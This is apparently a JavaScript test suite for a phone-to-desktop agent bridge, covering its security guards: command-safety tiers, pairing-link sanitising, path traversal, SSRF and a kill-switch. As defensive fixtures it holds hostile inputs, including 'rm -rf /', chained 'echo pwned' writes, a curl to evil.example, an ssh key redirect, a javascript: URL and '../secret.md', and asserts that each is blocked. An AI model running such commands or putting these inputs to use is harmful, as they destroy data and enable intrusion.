import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import {
  AuthRateLimiter,
  appendAuditEntry,
  appendAuditEntryMut,
  auditPromptCacheHygiene,
  evaluateCommandSafety,
  verifyAdminToken,
  verifyAuditChain,
} from "../bridge/security.mjs";
import { encodeQrMatrix, renderQrSvg, renderQrTerminal } from "../bridge/qr.mjs";
import { DEFAULT_BLUEPRINTS, renderBlueprintPrompt } from "../bridge/blueprints.mjs";
import { readBrainArtifactContent, readBrainTranscript } from "../bridge/lsClient.mjs";
import { createAgyHqServer } from "../bridge/server.mjs";
import {
  DEFAULT_LOCAL_BLUEPRINTS,
  HARDWARE_PROFILE,
  SKILL_LAUNCHERS,
  bridgeFetch,
  checkCommandLocal,
  defaultClientState,
  extractPairingFromText,
  loadClientState,
  sanitizePairing,
  validateBridgeUrlSecurity,
} from "../src/hqClient.mjs";
import { syncAndroidAssets } from "../scripts/sync-android.mjs";
import { scanTransformation } from "../../.agents/skills/transform-it/scripts/transform-audit.mjs";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const AGYHQ_ROOT = path.resolve(__dirname, "..");

test("1. Security: constant-time token check & O(1) incremental SHA-256 audit chain (5,000 entries)", () => {
  assert.equal(verifyAdminToken("agyhq_secret123", "agyhq_secret123"), true);
  assert.equal(verifyAdminToken("agyhq_wrong", "agyhq_secret123"), false);

  const ledger = [];
  for (let i = 0; i < 5000; i++) {
    appendAuditEntryMut(ledger, { actor: "pixel-10a", action: "OP", target: `t_${i}` });
  }
  assert.equal(verifyAuditChain(ledger, 0).valid, true);
  appendAuditEntry(ledger, { actor: "pixel-10a", action: "TAIL", target: "last" });
  assert.equal(verifyAuditChain(ledger, 5000).valid, true);

  const tampered = structuredClone(ledger.slice(0, 5));
  tampered[2].action = "FORGED";
  assert.equal(verifyAuditChain(tampered).valid, false);
});

test("2. Security: AuthRateLimiter blocks brute-force attempts with retry window", () => {
  const limiter = new AuthRateLimiter({ windowMs: 60_000, maxFailures: 3 });
  limiter.recordFailure("192.168.1.50");
  limiter.recordFailure("192.168.1.50");
  limiter.recordFailure("192.168.1.50");
  assert.equal(limiter.check("192.168.1.50").allowed, false);
  limiter.reset("192.168.1.50");
  assert.equal(limiter.check("192.168.1.50").allowed, true);
});

test("3. Security: defeats command-chaining allowlist bypasses (&&, ;, |, >)", () => {
  const policy = {
    toolExecutionPolicy: "strict",
    internetAccessPolicy: "ask",
    commandAllowlist: ["git status", "npm test"],
    commandDenylist: ["secret-wipe"],
  };
  assert.equal(evaluateCommandSafety("git status --short", policy).tier, "SAFE_READ");
  assert.equal(evaluateCommandSafety("git status && cf deploy --env production", policy).tier, "ELEVATED_REVIEW");
  assert.equal(evaluateCommandSafety("git status && cf deploy --env production", policy).allowed, false);
  assert.equal(evaluateCommandSafety("git status; echo pwned > ./file", policy).tier, "WORKSPACE_WRITE");
  assert.equal(evaluateCommandSafety("git status; echo pwned > ./file", policy).allowed, false);
  assert.equal(checkCommandLocal("git status && cf deploy --env production", policy).tier, "ELEVATED_REVIEW");
  assert.equal(evaluateCommandSafety("rm -rf /", policy).tier, "BLOCKED");
  // Redirection must not downgrade network/deploy commands past the approval gate.
  for (const cmd of ["curl http://evil.example/x > out.txt", "cf deploy > log.txt", "git status && ssh host < key"]) {
    assert.equal(evaluateCommandSafety(cmd, {}).tier, "ELEVATED_REVIEW", cmd);
    assert.equal(evaluateCommandSafety(cmd, {}).allowed, false, cmd);
    assert.equal(checkCommandLocal(cmd, {}).tier, "ELEVATED_REVIEW", cmd);
    assert.equal(checkCommandLocal(cmd, {}).allowed, false, cmd);
  }
  assert.equal(evaluateCommandSafety("echo hi > ./file", {}).tier, "WORKSPACE_WRITE");
});

test("4. Cache-Hygiene: enforces byte-stability, append-only mode, and TTL order", () => {
  const clean = auditPromptCacheHygiene({
    cache_control: { type: "ephemeral" },
    system: [{ type: "text", text: "Static system prompt", cache_control: { type: "ephemeral", ttl: "1h" } }],
    messages: [
      { role: "user", content: "Build app", cache_control: { type: "ephemeral", ttl: "5m" } },
      { role: "system", content: "MODUS: AUTONOM" },
    ],
  });
  assert.equal(clean.ok, true);
  assert.equal(clean.score, 100);
});

test("5. Privacy-Folie QR Generator: Black-on-White SVG + first-boot Terminal QR without auth deadlock", () => {
  const url = "http://192.168.178.25:4747/?pair=agyhq_testTokenPixel10a&bridge=http%3A%2F%2F192.168.178.25%3A4747";
  const matrix = encodeQrMatrix(url);
  assert.equal(matrix.grid[0][0], 1);
  assert.equal(matrix.grid[3][3], 1);
  const svg = renderQrSvg(url);
  assert.ok(svg.includes('fill="#ffffff"'));
  assert.ok(svg.includes('fill="#000000"'));
  const term = renderQrTerminal(url);
  assert.ok(term.split("\n").length >= 15);
});

test("6. Share-Sheet Secret Guard & Legacy Storage Migration", () => {
  const shared = "Hier koppeln: http://192.168.178.25:4747/?pair=agyhq_sec999&bridge=http%3A%2F%2F192.168.178.25%3A4747";
  const extracted = extractPairingFromText(shared);
  assert.equal(extracted.token, "agyhq_sec999");
  assert.equal(extracted.bridgeUrl, "http://192.168.178.25:4747");
  assert.equal(extractPairingFromText("Normaler Fehlerbericht ohne Token"), null);

  // Untrusted pairing links: any invalid bridge/fallback URL drops the whole pairing (token included)
  assert.deepEqual(sanitizePairing(extracted), {
    token: "agyhq_sec999",
    bridgeUrl: "http://192.168.178.25:4747",
    fallbackSimUrl: "",
  });
  const evil = extractPairingFromText("agyhq://pair?token=attacker&bridge=http%3A%2F%2Fevil.example.com%3A4747");
  assert.equal(evil.token, "attacker");
  assert.equal(sanitizePairing(evil), null);
  assert.equal(sanitizePairing({ token: "t", bridgeUrl: "javascript:alert(1)", fallbackSimUrl: "" }), null);
  assert.equal(sanitizePairing({ token: "t", bridgeUrl: "http://192.168.1.2:4747", fallbackSimUrl: "http://evil.example.com" }), null);
  assert.equal(sanitizePairing({ token: "", bridgeUrl: "http://192.168.1.2:4747" }), null);

  // Legacy migration test
  const memStore = new Map([
    [
      "agyhq_legacy_edition_v1",
      JSON.stringify({
        bridgeUrl: "http://100.64.1.9:4747",
        adminToken: "agyhq_migrated",
        outboxQueue: [{ promptText: "preserved" }],
      }),
    ],
  ]);
  const mockStorage = {
    get length() { return memStore.size; },
    key: (i) => [...memStore.keys()][i] || null,
    getItem: (k) => memStore.get(k) || null,
    setItem: (k, v) => memStore.set(k, v),
    removeItem: (k) => memStore.delete(k),
  };
  const migrated = loadClientState(mockStorage);
  assert.equal(migrated.bridgeUrl, "http://100.64.1.9:4747");
  assert.equal(migrated.adminToken, "agyhq_migrated");
  assert.equal(migrated.outboxQueue.length, 1);
  assert.equal(memStore.has("agyhq_legacy_edition_v1"), false);
});

test("7. O(1) Tail Transcript Reader & Path-Traversal Artifact Guard", () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "agyhq-tail-"));
  try {
    const convId = "conv_tail_stress";
    const logsDir = path.join(tmp, "brain", convId, ".system_generated", "logs");
    fs.mkdirSync(logsDir, { recursive: true });
    const rows = Array.from({ length: 10000 }, (_, i) =>
      JSON.stringify({ role: "assistant", content: `Step ${i}` })
    );
    fs.writeFileSync(path.join(logsDir, "transcript.jsonl"), rows.join("\n"));
    fs.writeFileSync(path.join(tmp, "brain", convId, "report.md"), "# Pixel Report\nClean.");

    const tail = readBrainTranscript(tmp, convId, 25);
    assert.equal(tail.available, true);
    assert.equal(tail.events.length, 25);
    assert.equal(tail.events[24].preview, "Step 9999");

    assert.equal(readBrainArtifactContent(tmp, convId, "report.md").ok, true);
    assert.equal(readBrainArtifactContent(tmp, convId, "../secret.md").ok, false);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("8. Sticky Dual-SIM Failover stays on SIM route without re-timing-out on dead Wi-Fi", async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "agyhq-sim-"));
  let deadHits = 0;
  const deadServer = (await import("node:http")).default.createServer((_req, res) => {
    deadHits++;
    res.destroy();
  });
  await new Promise((r) => deadServer.listen(0, "127.0.0.1", r));
  const deadPort = deadServer.address().port;

  const { server, state } = createAgyHqServer({
    stateFile: path.join(tmpDir, "s.json"),
    runtimeFile: path.join(tmpDir, "r.json"),
    distDir: path.join(AGYHQ_ROOT, "dist"),
  });
  await new Promise((r) => server.listen(0, "127.0.0.1", r));
  const simPort = server.address().port;

  try {
    const client = defaultClientState();
    client.bridgeUrl = `http://127.0.0.1:${deadPort}`;
    client.fallbackSimUrl = `http://127.0.0.1:${simPort}`;
    client.adminToken = state.adminToken;

    // 1st call fails over to SIM route
    const r1 = await bridgeFetch(client, "/api/hq/status", { timeoutMs: 2500 });
    assert.equal(r1.data.ok, true);
    assert.equal(client.activeRoute, "sim-fallback");
    assert.equal(deadHits, 1);

    // 2nd & 3rd calls go STRAIGHT to SIM route (deadHits stays 1 -> 0ms wasted!)
    await bridgeFetch(client, "/api/hq/status", { timeoutMs: 2500 });
    await bridgeFetch(client, "/api/hq/admin/state", { timeoutMs: 2500 });
    assert.equal(deadHits, 1);
  } finally {
    await new Promise((r) => deadServer.close(r));
    await new Promise((r) => server.close(r));
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test("9. Bridge E2E: Complete Lockdown Gate (policies, blueprints, sync-ls SSRF guard), Batch, SSE & 429", async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "agyhq-e2e-"));
  syncAndroidAssets();
  const distDir = path.join(AGYHQ_ROOT, "dist");
  const runtimeFile = path.join(tmpDir, "runtime.json");
  fs.writeFileSync(
    runtimeFile,
    JSON.stringify({ lsAddress: "127.0.0.1:59999", csrfToken: "mock_csrf", projectId: "proj_pixel" })
  );

  const mockConvs = [
    { id: "conv_1", annotations: { title: "S1", pinned: false }, state: { runState: "RUN_STATE_RUNNING" } },
  ];
  const mockCallLs = async (_cfg, method) => {
    if (method === "ListConversations") return { conversations: mockConvs };
    return { conversation: mockConvs[0] };
  };

  const { server, state } = createAgyHqServer({
    stateFile: path.join(tmpDir, "state.json"),
    runtimeFile,
    distDir,
    callLs: mockCallLs,
    rateLimit: { windowMs: 60_000, maxFailures: 4 },
  });

  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  const base = `http://127.0.0.1:${server.address().port}`;
  const headers = { "Content-Type": "application/json", "X-AgyHQ-Token": state.adminToken };

  try {
    // Unauthenticated malformed Host header / request path must not crash the bridge
    const http = await import("node:http");
    const rawStatus = (reqPath, hostHeader) =>
      new Promise((resolve, reject) => {
        http
          .get({ host: "127.0.0.1", port: server.address().port, path: reqPath, headers: { Host: hostHeader } }, (r) => {
            r.resume();
            resolve(r.statusCode);
          })
          .on("error", reject);
      });
    assert.equal(await rawStatus("/api/hq/health", "[bad"), 200);
    assert.equal(await rawStatus("//[bad", "localhost"), 400);
    assert.equal((await fetch(`${base}/api/hq/health`)).status, 200);

    // Reject non-loopback lsAddress SSRF in sync-ls
    const badSync = await fetch(`${base}/api/hq/admin/sync-ls`, {
      method: "POST",
      headers,
      body: JSON.stringify({ lsAddress: "evil.example.com:80", csrfToken: "x", appDataDir: "C:\\Windows" }),
    });
    assert.equal(badSync.status, 400);

    // Engage Kill-Switch -> blocks policies, blueprints, sync-ls, and conversation create
    await fetch(`${base}/api/hq/admin/kill-switch`, {
      method: "POST",
      headers,
      body: JSON.stringify({ active: true }),
    });
    for (const [ep, payload] of [
      ["/api/hq/conversations/create", { promptText: "Blocked" }],
      ["/api/hq/admin/policies", { sandboxEnabled: false }],
      ["/api/hq/blueprints/save", { title: "Blocked" }],
      ["/api/hq/admin/sync-ls", { lsAddress: "127.0.0.1:5000", csrfToken: "x" }],
    ]) {
      const r = await fetch(`${base}${ep}`, { method: "POST", headers, body: JSON.stringify(payload) });
      assert.equal(r.status, 423, `Expected ${ep} to be 423 Locked during Kill-Switch`);
    }
  } finally {
    await new Promise((resolve) => server.close(resolve));
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test("10. Transform-It Invariant: zero legacy residuals WITHOUT --exclude & executable Pixel 10a code anchors", () => {
  assert.equal(HARDWARE_PROFILE.deviceModel, "pixel-10a");
  assert.ok(renderBlueprintPrompt(DEFAULT_BLUEPRINTS[0], { target: "Pixel" }).includes("Pixel"));
  const legacyTerms = [
    ["nu", "bia"].join(""),
    ["udc", "-sharp"].join(""),
    ["udc", "Sharp"].join(""),
    ["red", "-ring"].join(""),
  ];
  const audit = scanTransformation(AGYHQ_ROOT, {
    fromTerms: legacyTerms,
    toAnchors: ["privacyShield", "punchHoleSafe", "dualSimFailover", "storage128Guard"],
    includeDist: true,
  });
  assert.deepEqual(audit.residualHits, []);
  assert.deepEqual(audit.missingAnchors, []);
});

test("11. Play Store Security: no RECORD_AUDIO, Speech <queries>, Backup exclusions, and Android 15 onTimeout", () => {
  const manifest = fs.readFileSync(path.join(AGYHQ_ROOT, "android", "app", "src", "main", "AndroidManifest.xml"), "utf8");
  assert.doesNotMatch(manifest, /RECORD_AUDIO/, "RECORD_AUDIO must not be declared for RecognizerIntent");
  assert.match(manifest, /android\.speech\.action\.RECOGNIZE_SPEECH/, "Android 11+ speech intent visibility required");
  assert.match(manifest, /android:dataExtractionRules="@xml\/data_extraction_rules"/);
  assert.match(manifest, /android:fullBackupContent="@xml\/backup_rules"/);

  const fgs = fs.readFileSync(
    path.join(AGYHQ_ROOT, "android", "app", "src", "main", "java", "dev", "paul1064", "agyhq", "AgyHqTelemetryService.java"),
    "utf8"
  );
  assert.match(fgs, /public void onTimeout\(int startId,\s*int fgsType\)/, "Android 15 dataSync 6h timeout handler required");
  assert.match(fgs, /FOREGROUND_SERVICE_TYPE_DATA_SYNC/);

  const appJs = fs.readFileSync(path.join(AGYHQ_ROOT, "src", "app.mjs"), "utf8");
  assert.doesNotMatch(appJs, /webkitSpeechRecognition/, "must not use direct WebView microphone capture");
});

test("12. Cleartext Guard & 2x Blueprint/Skill Scale", () => {
  assert.equal(validateBridgeUrlSecurity("http://192.168.178.25:4747").ok, true);
  assert.equal(validateBridgeUrlSecurity("http://100.90.12.4:4747").ok, true);
  assert.equal(validateBridgeUrlSecurity("http://my-pc.tailnet.ts.net:4747").ok, true);
  assert.equal(validateBridgeUrlSecurity("https://bridge.example.com").ok, true);
  assert.equal(validateBridgeUrlSecurity("http://public.example.com:4747").ok, false);

  assert.equal(DEFAULT_LOCAL_BLUEPRINTS.length, 8);
  assert.equal(SKILL_LAUNCHERS.length, 16);
  assert.equal(DEFAULT_BLUEPRINTS.length, 10);
});
